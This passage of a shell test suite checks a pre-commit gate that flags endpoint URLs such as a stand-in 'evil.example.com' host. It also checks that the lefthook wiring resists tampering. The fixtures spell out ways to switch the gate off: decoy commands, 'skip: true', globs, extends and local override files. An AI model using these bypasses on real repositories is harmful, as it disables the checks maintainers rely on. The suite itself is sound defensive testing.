# A submodule entry holds a commit id, not text, so there is nothing to read.
submodule_entry() {
  git add -A -f
  git update-index --add --cacheinfo "160000,0123456789012345678901234567890123456789,sub"
  mkdir sub
  "$sh" "$gate" "$@" 2>&1 </dev/null
}
in_scratch_repo submodule_entry --staged
expect_outcome "staged: a submodule entry is passed over" allow

in_scratch_repo submodule_entry
expect_outcome "tracked: a submodule entry is passed over" allow

# The real hook, where lefthook is installed. CI has none and pre-push does.
lefthook_run() {
  mkdir -p scripts
  cp "$source_root/lefthook.yml" lefthook.yml
  cp "$gate" scripts/check-endpoints.sh
  # lefthook saves unstaged changes with git stash create, which needs a commit.
  commit_staged
  case "${2:-}" in
    clean-file) printf 'clean\n' > "$1";;
    *) printf '%s\n' "$evil_prose" > "$1";;
  esac
  git add -A -f
  case "${2:-}" in
    clean-worktree) printf 'clean\n' > "$1";;
  esac
  unset LEFTHOOK LEFTHOOK_EXCLUDE LEFTHOOK_QUIET
  lefthook run pre-commit --command endpoints --no-auto-install --no-tty 2>&1 </dev/null
}
# The report is asserted, so that lefthook failing on its own account is not read
# as the gate blocking, and the clean run shows the command ran.
expect_lefthook() {
  local name="$1" want_rc="$2" want="$3"
  case "$scratch_rc:$scratch_out" in
    "$want_rc":*"$want"*)
      pass=$((pass + 1)); printf 'ok   %s\n' "$name";;
    *)
      fail=$((fail + 1)); printf 'FAIL %s (exit %s, wanted exit %s saying "%s")\n%s\n' "$name" "$scratch_rc" "$want_rc" "$want" "$scratch_out";;
  esac
}
if command -v lefthook >/dev/null 2>&1; then
  in_scratch_repo lefthook_run " lead.md"
  expect_lefthook "lefthook: a leading space reaches the gate" 1 "evil.example.com"
  in_scratch_repo lefthook_run "trail.md "
  expect_lefthook "lefthook: a trailing space reaches the gate" 1 "evil.example.com"
  in_scratch_repo lefthook_run "a.md" clean-worktree
  expect_lefthook "lefthook: a URL cleaned from the worktree is still read" 1 "evil.example.com"
  in_scratch_repo lefthook_run "a.md" clean-file
  expect_lefthook "lefthook: a clean file passes" 0 "endpoints"
else
  printf 'skip lefthook is not installed, so the real hook was not run\n'
fi

# --- the hook's wiring ----------------------------------------------------------

# A gate protects nothing unless the hook runs it, and a grep for the expected
# line is satisfied by a decoy command holding it, or by `skip: true` beside it.
# So the real command must be the expected line and nothing else, and no key that
# can switch off a command may sit above it. A new key here fails loudly; add it
# to this list if it cannot stop the hook. An untracked lefthook-local.yml is a
# developer's own, and is not seen here; CI's no-argument scan does not use a hook.
#
# Both gates that list what is staged themselves are pinned. $2 is the command and
# $3 what it runs; endpoints is the default.
hook_wiring_ok() {
  awk -v want_command="    ${2:-endpoints}:" -v want_run="      run: ${3:-scripts/check-endpoints.sh --staged}" '
    /^[[:space:]]*(#.*)?$/ { next }
    /^[^ ]/ {
      hook = $0; section = ""; command = ""
      if (hook != "pre-commit:" && hook != "pre-push:") bad = 1
      next
    }
    hook != "pre-commit:" { next }
    /^  [^ ]/ {
      section = $0; command = ""
      if (section != "  parallel: true" && section != "  commands:") bad = 1
      next
    }
    section != "  commands:" { bad = 1; next }
    /^    [^ ]/ {
      command = $0
      if (command == want_command) found++
      next
    }
    command == want_command {
      lines++
      if ($0 != want_run) bad = 1
    }
    END { exit !(found == 1 && lines == 1 && !bad) }
  ' "$1"
}

if hook_wiring_ok "$source_root/lefthook.yml"; then
  pass=$((pass + 1)); printf 'ok   the pre-commit hook runs the gate on what is staged\n'
else
  fail=$((fail + 1)); printf 'FAIL the pre-commit hook must run scripts/check-endpoints.sh --staged, and nothing in lefthook.yml may switch it off\n'
fi

hygiene_run='scripts/check-oss-hygiene.sh --staged'
if hook_wiring_ok "$source_root/lefthook.yml" oss-hygiene "$hygiene_run"; then
  pass=$((pass + 1)); printf 'ok   the pre-commit hook runs the hygiene gate on what is staged\n'
else
  fail=$((fail + 1)); printf 'FAIL the pre-commit hook must run scripts/check-oss-hygiene.sh --staged, and nothing in lefthook.yml may switch it off\n'
fi

# lefthook-local.yml overrides lefthook.yml, so committing one with `skip: true`
# would switch the command off for everyone. This reads a listing of tracked paths
# and goes by name only. Case is ignored, because a filesystem that ignores it
# finds Lefthook-Local.yml all the same. A tracked path that is exactly .config is
# a symlink or a file: lefthook follows the link, and no name under it is listed.
only_wired_hook_config() {
  [ -z "$(grep -iE '^(\.config|(\.config/)?\.?lefthook(-local)?\.[a-z]+)$' | grep -vx 'lefthook\.yml')" ]
}

if git -C "$source_root" ls-files | only_wired_hook_config; then
  pass=$((pass + 1)); printf 'ok   lefthook.yml is the only hook configuration tracked\n'
else
  fail=$((fail + 1)); printf 'FAIL lefthook.yml must be the only hook configuration tracked\n'
fi

for hook_config in lefthook-local.yml .lefthook-local.yml .lefthook.yml lefthook.toml .config/lefthook-local.yaml \
  Lefthook-Local.yml LEFTHOOK-LOCAL.YML lefthook-local.YML Lefthook.yml .LEFTHOOK.yml .CONFIG/lefthook.yml .config; do
  if printf 'lefthook.yml\n%s\n' "$hook_config" | only_wired_hook_config; then
    fail=$((fail + 1)); printf 'FAIL the hook configuration check accepted %s\n' "$hook_config"
  else
    pass=$((pass + 1)); printf 'ok   the hook configuration check refuses %s\n' "$hook_config"
  fi
done

wiring_fixture="$(mktemp)"
# Each fixture is a wiring that does not run the gate on what is staged.
expect_wiring_refused() {
  local name="$1"
  printf '%s\n' "$2" > "$wiring_fixture"
  if hook_wiring_ok "$wiring_fixture" ${3+"$3"} ${4+"$4"}; then
    fail=$((fail + 1)); printf 'FAIL the wiring check accepted %s\n' "$name"
  else
    pass=$((pass + 1)); printf 'ok   the wiring check refuses %s\n' "$name"
  fi
}
good_run='      run: scripts/check-endpoints.sh --staged'

expect_wiring_refused "the command with nothing to run" "pre-commit:
  commands:
    endpoints:"
expect_wiring_refused "the names lefthook passes" "pre-commit:
  commands:
    endpoints:
      run: scripts/check-endpoints.sh -- {staged_files}"
expect_wiring_refused "a decoy command holding the line" "pre-commit:
  commands:
    decoy:
$good_run
    endpoints:
      run: 'true'"
expect_wiring_refused "a decoy command and no real one" "pre-commit:
  commands:
    decoy:
$good_run"
expect_wiring_refused "skip on the real command" "pre-commit:
  commands:
    endpoints:
$good_run
      skip: true"
expect_wiring_refused "a glob on the real command" "pre-commit:
  commands:
    endpoints:
      glob: '*.rs'
$good_run"
expect_wiring_refused "the line in a comment" "pre-commit:
  commands:
    endpoints:
      # run: scripts/check-endpoints.sh --staged
      run: 'true'"
expect_wiring_refused "the command under another hook" "pre-push:
  commands:
    endpoints:
$good_run"
expect_wiring_refused "skip on the whole hook" "pre-commit:
  skip: true
  commands:
    endpoints:
$good_run"
expect_wiring_refused "a second definition of the command" "pre-commit:
  commands:
    endpoints:
$good_run
    endpoints:
$good_run"
expect_wiring_refused "a configuration pulled in from elsewhere" "extends:
  - other.yml
pre-commit:
  commands:
    endpoints:
$good_run"
good_hygiene_run="      run: $hygiene_run"
expect_wiring_refused "the hygiene command with nothing to run" "pre-commit:
  commands:
    oss-hygiene:" oss-hygiene "$hygiene_run"
expect_wiring_refused "the names lefthook passes to the hygiene gate" "pre-commit:
  commands:
    oss-hygiene:
      run: scripts/check-oss-hygiene.sh {staged_files}" oss-hygiene "$hygiene_run"
expect_wiring_refused "a decoy command holding the hygiene line" "pre-commit:
  commands:
    decoy:
$good_hygiene_run
    oss-hygiene:
      run: 'true'" oss-hygiene "$hygiene_run"
expect_wiring_refused "skip on the hygiene command" "pre-commit:
  commands:
    oss-hygiene:
$good_hygiene_run
      skip: true" oss-hygiene "$hygiene_run"
expect_wiring_refused "a glob on the hygiene command" "pre-commit:
  commands:
    oss-hygiene:
      glob: '*.rs'
$good_hygiene_run" oss-hygiene "$hygiene_run"
expect_wiring_refused "the endpoints line on the hygiene command" "pre-commit:
  commands:
    oss-hygiene:
$good_run" oss-hygiene "$hygiene_run"
rm -f "$wiring_fixture"

# --- the harness itself ---------------------------------------------------------

# A hook runs this suite with these set. Left in place, they would point the
# scratch repository back at this checkout; pointed nowhere, git init fails instead.
probe_hook_env() {
  (
    export GIT_DIR=/nonexistent/git GIT_WORK_TREE=/nonexistent/tree GIT_INDEX_FILE=/nonexistent/index
    in_scratch_repo stage_and_run a.md "$evil_prose"
    exit "$scratch_rc"
  )
}
# Exit 1 means the file was staged and read, which needs all three cleared: under a
# leftover GIT_INDEX_FILE the add fails, and the gate has nothing to report.
probe_hook_env
if [ "$?" -eq 1 ]; then
  pass=$((pass + 1)); printf 'ok   the harness clears the variables a hook sets\n'
else
  fail=$((fail + 1)); printf 'FAIL the harness must clear the variables a hook sets\n'
fi

# Run from a scratch directory, so that a guard disabled here runs its git there
# instead of in this checkout.
probe_scratch_guard() {
  local stub sandbox
  sandbox="$(mktemp -d)" || exit 3
  stub="$1"
  mkdir -p "$sandbox/stub"
  printf '#!/bin/sh\nexit %s\n' "$stub" > "$sandbox/stub/mktemp"
  chmod +x "$sandbox/stub/mktemp"
  probe_out="$(
    unset GIT_DIR GIT_WORK_TREE GIT_INDEX_FILE
    cd "$sandbox" || exit 9
    PATH="$sandbox/stub:$PATH"
    in_scratch_repo true
    printf 'returned %s\n' "$scratch_rc"
  )"; probe_rc=$?
  rm -rf "$sandbox"
}

probe_scratch_guard 1
if [ "$probe_rc" -eq 3 ] && [ -z "$probe_out" ]; then
  pass=$((pass + 1)); printf 'ok   a failed mktemp stops the harness\n'
else
  fail=$((fail + 1)); printf 'FAIL a failed mktemp must stop the harness (exit %s)\n%s\n' "$probe_rc" "$probe_out"
fi

probe_scratch_guard 0
if [ "$probe_out" = "returned 3" ]; then
  pass=$((pass + 1)); printf 'ok   an empty mktemp result never reaches cd\n'
else
  fail=$((fail + 1)); printf 'FAIL an empty mktemp result must not reach cd (exit %s)\n%s\n' "$probe_rc" "$probe_out"
fi

printf '\n%s passed, %s failed\n' "$pass" "$fail"
[ "$fail" -eq 0 ]
